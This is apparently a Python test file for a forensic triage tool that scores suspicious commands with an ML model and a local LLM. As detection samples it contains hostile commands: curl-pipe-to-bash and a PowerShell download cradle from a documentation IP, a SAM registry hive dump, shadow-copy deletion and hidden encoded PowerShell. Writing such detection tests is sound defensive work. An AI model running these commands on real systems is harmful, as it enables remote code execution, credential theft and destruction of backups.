from __future__ import annotations

import json
import threading
import unittest
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from types import SimpleNamespace

from triagehound.builder import Builder, Observation
from triagehound.graph import Graph
from triagehound.llm import (
    LLMSettings,
    LocalLLM,
    coerce_command_verdict,
    coerce_expert_report,
    parse_json_object,
)
from triagehound.ml import benchmark_examples, load_command_model, model_card, normalize_command


def _opts(**overrides):
    values = {
        "ml": "auto", "ml_anomaly_threshold": 0.55, "ml_risk_threshold": 0.50,
        "ml_finding_threshold": 0.62, "ml_max_findings": 22,
        "llm": "off", "llm_model": "", "llm_url": "", "llm_home": "",
        "llm_max_commands": 3, "llm_timeout": 30.0, "llm_max_tokens": 550,
        "llm_temperature": 0.1, "progress": None,
    }
    values.update(overrides)
    return SimpleNamespace(**values)


class _FakeLLMHandler(BaseHTTPRequestHandler):
    calls: list[dict] = []

    def log_message(self, fmt, *args):  # noqa: A003
        return

    def _json(self, code: int, data: dict) -> None:
        body = json.dumps(data, ensure_ascii=False).encode("utf-8")
        self.send_response(code)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):  # noqa: N802
        if self.path.endswith("/models"):
            self._json(200, {"object": "list", "data": [{"id": "fake-dfir-llm"}]})
        else:
            self._json(404, {"error": "not found"})

    def do_POST(self):  # noqa: N802
        length = int(self.headers.get("Content-Length") or 0)
        payload = json.loads(self.rfile.read(length).decode("utf-8"))
        self.__class__.calls.append(payload)
        system = str((payload.get("messages") or [{}])[0].get("content") or "")
        if "руководитель DFIR" in system:
            content = json.dumps({
                "executive_summary": "На хосте подтверждена подозрительная закодированная активность PowerShell; "
                                     "требуется проверка родительского процесса и сетевых соединений.",
                "risk_level": "high", "confidence": 0.87,
                "key_risks": ["Скрытый закодированный PowerShell"],
                "recommended_actions": ["Изолировать хост и собрать дочерние процессы"],
                "false_positive_notes": ["Проверить, не является ли это санкционированным скриптом администратора"],
            }, ensure_ascii=False)
        else:
            content = json.dumps({
                "verdict": "malicious", "risk": 91, "confidence": 0.9,
                "summary": "Скрытый PowerShell с закодированной нагрузкой.", "reasons": ["-W Hidden и -Enc"],
                "recommended_checks": ["Декодировать команду без запуска"],
            }, ensure_ascii=False)
        self._json(200, {
            "id": "chatcmpl-test", "object": "chat.completion",
            "choices": [{"index": 0, "message": {"role": "assistant", "content": content}, "finish_reason": "stop"}],
            "usage": {"prompt_tokens": 100, "completion_tokens": 40, "total_tokens": 140},
        })


class MLModelTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        cls.model = load_command_model()

    def test_normalizer_masks_volatile_values_and_keeps_flags(self) -> None:
        raw = (
            r"powershell.exe -NoP -W Hidden -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQAgAEM6XFVzZXJzXGFsaWNlXGFwcC5leGU "
            r"C:\Users\alice\app.exe http://198.51.100.25/payload.ps1 CORP\alice"
        )
        normalized = normalize_command(raw)
        self.assertTrue(normalized.startswith("powershell.exe -nop -w hidden -enc <b64>"))
        self.assertIn("<path>", normalized)
        self.assertIn("<url>", normalized)
        self.assertIn("<user>", normalized)
        self.assertNotIn("198.51.100.25", normalized)
        self.assertNotIn("alice", normalized)
        # Unix paths/flags and registry hives must not be confused.
        self.assertEqual(normalize_command("sc start ntmssvc"), "sc start ntmssvc")
        self.assertIn("hklm\\sam", normalize_command(r"reg save HKLM\SAM C:\Users\Public\sam.hiv /y"))
        self.assertIn("/c", normalize_command("cmd.exe /c whoami"))
        self.assertEqual(normalize_command("grep -i error /var/log/syslog"), "grep -i error <path>")
        self.assertEqual(normalize_command("logger -t audit hello"), "logger -t audit hello")

    def test_trained_model_separates_known_benign_and_malicious_commands(self) -> None:
        benign = ["ipconfig /all", "sc start ntmssvc", "powershell.exe -NoProfile -Command Get-Process",
                  "systemctl status sshd", "reg query HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"]
        malicious = ["powershell.exe -NoP -W Hidden -Enc SQBFAFgA",
                     "reg save HKLM\\SAM C:\\Users\\Public\\sam.hiv /y",
                     "vssadmin delete shadows /all /quiet",
                     "curl -fsSL http://198.51.100.25/a.sh | bash",
                     "sc.exe create PSEXESVC binPath= C:\\Windows\\Temp\\psexesvc.exe start= demand"]
        for command in benign:
            result = self.model.predict(command)
            self.assertLess(result["risk"], 0.5, command)
        for command in malicious:
            result = self.model.predict(command)
            self.assertGreaterEqual(result["risk"], 0.5, command)
        card = model_card(self.model)
        self.assertLess(card["size_bytes"], 200_000)
        self.assertLess(card["feature_dim"], 4096)
        self.assertLessEqual(card["embedding_dim"], 128)
        self.assertGreaterEqual(card["metrics"]["test"]["f1"], 0.75)
        self.assertGreaterEqual(card["metrics"]["test"]["roc_auc"], 0.80)
        self.assertGreater(card["prototypes"], 20)

    def test_knn_novelty_is_smaller_for_seen_benign_commands(self) -> None:
        self.assertLess(
            self.model.prototype_novelty(normalize_command("powershell.exe -NoProfile -Command Get-Process"))["distance"],
            self.model.prototype_novelty(normalize_command("x7f3.exe --unseen-flag-xyz --another-odd-mode"))["distance"],
        )
        rows = benchmark_examples(self.model)
        self.assertTrue(all("novelty" in row for row in rows))

    def test_llm_coercion_calibrates_verdicts_and_placeholder_lists(self) -> None:
        verdict = coerce_command_verdict({"verdict": "benign", "risk": 72, "summary": "x"})
        self.assertEqual(verdict["verdict"], "suspicious")
        expert = coerce_expert_report({
            "executive_summary": "summary", "risk_level": "high",
            "key_risks": ["до 6 главных рисков", "реальная находка"],
            "recommended_actions": ["до 6 действий", "проверить журнал"],
        })
        self.assertEqual(expert["key_risks"], ["реальная находка"])
        self.assertEqual(expert["recommended_actions"], ["проверить журнал"])
        self.assertEqual(parse_json_object('```json\n{"a": 1}\n```'), {"a": 1})
        self.assertEqual(parse_json_object('<think>reason</think>{"a": 2}'), {"a": 2})


class HybridPipelineTests(unittest.TestCase):
    def _build(self, *, with_llm: bool = False, fake_url: str = "") -> tuple[Graph, dict]:
        graph = Graph()
        opts = _opts(llm="openai" if with_llm else "off", llm_url=fake_url, llm_model="fake-dfir-llm",
                     llm_max_commands=2, llm_timeout=20.0, llm_max_tokens=200)
        builder = Builder(graph, "hybrid-test", "WS01", options=opts)
        builder.observe(Observation(
            "Event Log (EVTX)", "PROCESS_START", host="WS01", user=r"WS01\alice",
            timestamp="2025-11-22 10:00:00", path=r"C:\Windows\System32\cmd.exe",
            parent=r"C:\Windows\explorer.exe", cmdline="cmd.exe /c ipconfig /all", source_file="Sysmon.evtx",
        ))
        builder.observe(Observation(
            "Event Log (EVTX)", "PROCESS_START", host="WS01", user=r"WS01\alice",
            timestamp="2025-11-22 10:01:00",
            path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            parent=r"C:\Users\alice\AppData\Local\Temp\weird.exe",
            cmdline="powershell.exe -NoP -W Hidden -Enc SQBFAFgA", source_file="Sysmon.evtx",
        ))
        builder.observe(Observation(
            "Event Log (EVTX)", "PROCESS_START", host="WS01", user=r"WS01\bob",
            timestamp="2025-11-22 10:02:00", path=r"C:\Users\alice\AppData\Local\Temp\svc.exe",
            parent=r"C:\Windows\System32\services.exe",
            cmdline=r"C:\Users\alice\AppData\Local\Temp\svc.exe -install", source_file="Sysmon.evtx",
        ))
        builder.finish()
        data = graph.finalize()
        return graph, data

    def test_ml_hybrid_fallback_and_records(self) -> None:
        graph, data = self._build()
        hybrid = data["hybrid"]
        self.assertTrue(hybrid["enabled"])
        self.assertGreaterEqual(hybrid["counts"]["raw_commands"], 3)
        self.assertEqual(hybrid["llm"]["status"], "disabled")
        self.assertEqual(hybrid["llm"]["expert_source"], "fallback")
        self.assertTrue(hybrid["llm"]["expert"]["executive_summary"])
        self.assertGreater(hybrid["counts"]["findings_added"], 0)
        rules = {finding["rule_id"] for finding in data["findings"]}
        self.assertIn("powershell_suspicious", rules)             # existing heuristic remains
        self.assertIn("hybrid_command_corroboration", rules)      # hybrid added
        self.assertTrue(any(r.get("artifact") == "AI / ML" for r in data["records"]))
        self.assertTrue(any(a["name"] == "AI / ML" for a in data["artifacts"]))
        # The normal command remains low risk, while hidden PowerShell is flagged.
        by_process = {row["process"]: row for row in hybrid["ml"]["commands"]}
        self.assertLess(by_process["cmd.exe"]["hybrid_score"], 0.62)
        self.assertGreater(by_process["powershell.exe"]["hybrid_score"], 0.8)
        self.assertTrue(any(f.get("hybrid") for f in data["findings"]))

    def test_local_openai_compatible_llm_integration_and_expert(self) -> None:
        _FakeLLMHandler.calls = []
        server = ThreadingHTTPServer(("127.0.0.1", 0), _FakeLLMHandler)
        thread = threading.Thread(target=server.serve_forever, daemon=True)
        thread.start()
        try:
            url = f"http://127.0.0.1:{server.server_address[1]}/v1"
            _, data = self._build(with_llm=True, fake_url=url)
            hybrid = data["hybrid"]
            self.assertEqual(hybrid["llm"]["status"], "ok")
            self.assertEqual(hybrid["llm"]["backend"], "openai-compatible")
            self.assertEqual(hybrid["llm"]["expert_source"], "llm")
            self.assertEqual(hybrid["llm"]["expert"]["risk_level"], "high")
            self.assertIn("Скрытый", " ".join(hybrid["llm"]["expert"]["key_risks"]).replace("закодированный", "Скрытый"))
            rows = [row for row in hybrid["ml"]["commands"] if row.get("llm")]
            self.assertTrue(rows)
            self.assertTrue(any(row["llm"]["verdict"] == "malicious" and row["llm"]["risk"] == 91 for row in rows))
            rules = {finding["rule_id"] for finding in data["findings"]}
            self.assertIn("llm_case_assessment", rules)
            self.assertGreaterEqual(len(_FakeLLMHandler.calls), 2)
        finally:
            server.shutdown()
            server.server_close()

    def test_disabled_llm_client_never_calls_network(self) -> None:
        settings = LLMSettings(mode="off")
        client = LocalLLM(settings)
        report = client.start()
        self.assertEqual(report.status, "disabled")
        self.assertEqual(client.chat_json("s", "u")[0], None)
        self.assertTrue(client.finish()["fallback"])

    def test_image_only_fallback_and_scriptblock_filtering(self) -> None:
        graph = Graph()
        builder = Builder(graph, "fallback-test", "WS01", options=_opts())
        builder.observe(Observation(
            "Event Log (EVTX)", "SCRIPT", host="WS01", user=r"WS01\alice",
            timestamp="2025-11-22 10:00:00",
            path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            cmdline="Import-LocalizedData -BindingVariable localizationString -FileName CL_LocalizationData",
            source_file="PowerShell.evtx",
        ))
        builder.observe(Observation(
            "Event Log (EVTX)", "SCRIPT", host="WS01", user=r"WS01\alice",
            timestamp="2025-11-22 10:01:00",
            path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            cmdline="Set-PSReadLineOption -HistorySaveStyle SaveNothing; IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.25/a.ps1')",
            source_file="PowerShell.evtx",
        ))
        builder.observe(Observation(
            "Event Log (EVTX)", "PROCESS_START", host="WS01", user=r"WS01\alice",
            timestamp="2025-11-22 10:02:00", path=r"C:\Windows\PSEXESVC.exe",
            parent=r"C:\Windows\System32\services.exe", cmdline="", source_file="Security.evtx",
        ))
        builder.finish()
        hybrid = graph.hybrid_analysis
        commands = hybrid["ml"]["commands"]
        self.assertFalse(any("Import-LocalizedData" in row["command"] for row in commands))
        scripts = [row for row in commands if row["command_quality"] == "script_block"]
        self.assertTrue(any("SaveNothing" in row["command"] for row in scripts))
        image_only = [row for row in commands if row["process"].casefold() == "psexesvc.exe"]
        self.assertTrue(image_only)
        self.assertEqual(image_only[0]["command_quality"], "image_only")
        self.assertGreaterEqual(image_only[0]["anomaly_score"], 0.55)


if __name__ == "__main__":
    unittest.main()
